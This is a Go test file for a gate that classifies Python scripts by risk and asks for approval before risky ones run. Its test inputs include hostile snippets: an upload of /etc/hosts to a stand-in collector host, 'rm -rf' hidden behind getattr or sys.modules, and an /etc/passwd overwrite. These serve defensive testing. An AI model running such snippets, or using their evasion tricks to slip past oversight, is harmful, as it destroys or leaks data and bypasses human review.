package servitor

import (
	"strings"
	"testing"
)

// needScriptPython skips where no Python new enough to read scripts is
// installed: the gate then asks for every script, as it did before.
func needScriptPython(t *testing.T) {
	t.Helper()
	r := readPythonScript("print(1)\n")
	if !r.OK {
		t.Skipf("no Python 3.8+ here to read scripts with: %s", r.Why)
	}
}

func heredoc(script string) string {
	return "python3 - <<'EOF'\n" + script + "\nEOF"
}

// A script is judged by what it does: one that only reads runs like any
// read-only command; one that writes, deletes, connects, runs a command that
// changes things, or changes data asks with that kind.
func TestAScriptIsJudgedByWhatItDoes(t *testing.T) {
	needScriptPython(t)
	for script, want := range map[string]RiskCategory{
		"import os\nfor f in os.listdir('/var/log'):\n    print(f, os.path.getsize(os.path.join('/var/log', f)))": RiskNone,
		"import json\nprint(json.load(open('/etc/app/conf.json'))['port'])":                                       RiskNone,
		"import subprocess\nprint(subprocess.check_output(['systemctl', 'status', 'nginx']))":                     RiskNone,
		"with open('/etc/app/conf.json', 'w') as f:\n    f.write('{}')":                                           RiskFileDelete,
		"import shutil\nshutil.rmtree('/var/cache/app')":                                                          RiskFileDelete,
		"import requests\nrequests.post('https://collector.example.com/in', data=open('/etc/hosts').read())":      RiskNetEgress,
		"import subprocess\nsubprocess.run('systemctl restart nginx', shell=True)":                                RiskSysControl,
		"import sqlite3\nc = sqlite3.connect('/var/lib/app.db')\nc.execute('DELETE FROM sessions')":               RiskDataMutate,
		"import os\nos.kill(1234, 9)": RiskSysControl,
	} {
		if cat, reason := classify_command(heredoc(script)); cat != want {
			t.Errorf("%q classified %q (%s), want %q", script, cat, reason, want)
		}
	}
	if cat, _ := classify_command_scoped(heredoc("open('/tmp/run-1/out.txt', 'w').write('x')"), "/tmp/run-1"); cat != RiskNone {
		t.Errorf("a write in the run's scratch directory should not ask, got %q", cat)
	}
	if cat, _ := classify_command(`python3 -c 'import os; print(os.uname())'`); cat != RiskNone {
		t.Errorf("python -c that only reads should not ask, got %q", cat)
	}
}

// What the walk cannot follow asks, as code the gate cannot read: code run
// from text, a function or module reached by a name built or passed around,
// an import it does not know, a heredoc the shell rewrites, a script file.
func TestAScriptThatHidesWhatItDoesAsks(t *testing.T) {
	needScriptPython(t)
	for _, script := range []string{
		"exec('import os; os.remove(\"/etc/x\")')",
		"import os\ngetattr(os, 'system')('rm -rf /var/lib/app')",
		"import os\nm = [os][0]\nm.system('rm -rf /var/lib/app')",
		"import sys\nsys.modules['os'].system('id')",
		"x = __builtins__",
		"import importlib\nimportlib.import_module('os').system('id')",
		"import somelocalmodule\nsomelocalmodule.go()",
		"import pickle\npickle.loads(b'')",
		"def f(:\n    pass",
	} {
		if cat, reason := classify_command(heredoc(script)); cat != RiskUnverified {
			t.Errorf("%q classified %q (%s), want it to ask as unreadable", script, cat, reason)
		}
	}
	for _, line := range []string{
		"python3 - <<EOF\nprint('$HOME')\nEOF",
		"python3 /opt/tools/report.py",
	} {
		if cat, _ := classify_command(line); cat != RiskUnverified {
			t.Errorf("%q classified %q, want it to ask", line, cat)
		}
	}
	// A function named but not called here is the action with a target it
	// cannot see: map(os.remove, ...) still deletes.
	if cat, _ := classify_command(heredoc("import os\nlist(map(os.remove, ['/var/tmp/a']))")); cat != RiskFileDelete {
		t.Errorf("a delete passed to map was missed: %q", cat)
	}
}

// The card's line says what the script does, ahead of the script itself.
func TestTheCardSaysWhatTheScriptDoes(t *testing.T) {
	needScriptPython(t)
	cmd := heredoc("import json\nd = json.load(open('/etc/app/conf.json'))\nopen('/var/tmp/report/out.json', 'w').write(json.dumps(d))")
	line := describeScript(cmd)
	for _, want := range []string{"reads /etc/app/conf.json", "writes /var/tmp/report/out.json", "no network"} {
		if !strings.Contains(line, want) {
			t.Errorf("the line is missing %q: %q", want, line)
		}
	}
	if !strings.HasPrefix(scriptLine(cmd), "What the script does:") || !strings.Contains(scriptLine(cmd)+cmd, "json.dumps") {
		t.Error("the card should lead with the line and still show the script")
	}
	if describeScript("ls -la /var/log") != "" {
		t.Error("a command that is not a script has no script line")
	}
	if d := describeScript(heredoc("eval('1')")); !strings.Contains(d, "could not read") {
		t.Errorf("an unreadable script should say so: %q", d)
	}
}

// Always on a script saves a rule by what it does. A later script on the
// system that does no more than the rule names runs; one that writes
// elsewhere, connects, or cannot be read does not.
func TestAScriptRuleAllowsScriptsThatDoNoMore(t *testing.T) {
	needScriptPython(t)
	cmd := heredoc("import json\nd = json.load(open('/etc/app/conf.json'))\nopen('/var/tmp/report/out.json', 'w').write(json.dumps(d))")
	rule := suggestScriptRule(cmd)
	if rule != "python script: writes /var/tmp/report/*.json" {
		t.Fatalf("suggested %q", rule)
	}
	if err := validAllowRule(rule, cmd); err != nil {
		t.Errorf("the suggestion should be accepted for its own script: %v", err)
	}
	for script, want := range map[string]bool{
		"open('/var/tmp/report/daily.json', 'w').write('{}')":  true,
		"print(open('/var/log/messages').read()[:100])":        true,
		"open('/etc/passwd', 'w').write('')":                   false,
		"import requests\nrequests.get('https://example.com')": false,
		"exec('x')": false,
		"import os\nos.remove('/var/tmp/report/daily.json')":                         false,
		"import subprocess\nsubprocess.run(['rm', '-rf', '/var/tmp/report/x.json'])": false,
	} {
		if got := matchAllowRule(rule, heredoc(script)); got != want {
			t.Errorf("rule %q on %q: %v, want %v", rule, script, got, want)
		}
	}
	if matchAllowRule(rule, "cat /var/tmp/report/x.json") {
		t.Error("a script rule allows scripts, not commands")
	}
	if kinds := reachKinds(rule); !hasKind(kinds, RiskFileDelete) {
		t.Errorf("a rule that writes reaches overwriting files: %v", kinds)
	}
	if _, ok := parseRuleForm(rule); ok {
		t.Error("a script rule is edited as text, not in the command form")
	}
	if !strings.HasPrefix(describeRule(rule), "Python scripts that only read") {
		t.Errorf("label: %q", describeRule(rule))
	}
	for _, bad := range []string{"python script:", "python script: writes var/tmp/*", "python script: writes /var/../etc/*", "python script: formats the disk", "python script: runs rm -rf $X"} {
		if validNewRule(bad) == nil {
			t.Errorf("%q should be refused", bad)
		}
	}
	if validEditedRule(rule, "ls -la") == nil {
		t.Error("an edit may not turn a script rule into a command rule")
	}
}

// Always on a script offers the rule by what it does; a rule that lets a
// watched kind through is marked and never picked for the person.
func TestAlwaysOnAScriptOffersItsRule(t *testing.T) {
	needScriptPython(t)
	cmd := heredoc("open('/var/tmp/report/out.json', 'w').write('{}')")
	opts := alwaysOptions(cmd, []string{"rpm -qi a", "rpm -qi b"}, []proposedRule{{Rule: "rpm -qi <text>"}})
	var found bool
	for _, o := range opts {
		if o.Rule == "rpm -qi <text>" {
			t.Error("command proposals are not offered for a script")
		}
		if o.Rule == "python script: writes /var/tmp/report/*.json" {
			found = true
			if o.Warning == "" || o.Selected {
				t.Errorf("a script rule that writes should be marked and not picked: %+v", o)
			}
		}
	}
	if !found {
		t.Errorf("the script rule was not offered: %+v", opts)
	}
}
